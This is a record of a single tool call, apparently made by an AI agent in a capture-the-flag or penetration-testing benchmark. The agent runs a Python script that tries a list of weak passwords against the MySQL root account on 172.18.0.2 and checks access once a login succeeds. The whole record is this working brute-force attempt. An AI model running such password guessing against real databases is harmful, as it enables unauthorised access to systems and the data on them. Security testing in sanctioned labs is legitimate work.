# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"补充尝试 MySQL root 弱口令","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY' 2\u003e/dev/null\nimport pymysql\npw=['challenge','xbow','123456','root123','mysql123','P@ssw0rd','secret','admin','password123','flag','toor','12345678','qwerty','letmein']\nfor p in pw:\n    try:\n        c=pymysql.connect(host='172.18.0.2',port=3306,user='root',password=p,connect_timeout=4,read_timeout=6)\n        print('ROOT OK',repr(p)); cur=c.cursor(); cur.execute('select current_user()'); print(cur.fetchone()); c.close(); break\n    except Exception as e:\n        print('root fail',repr(p),str(e)[:90])\nPY","timeout":60},"identifier":"try_root_passwords"}
```

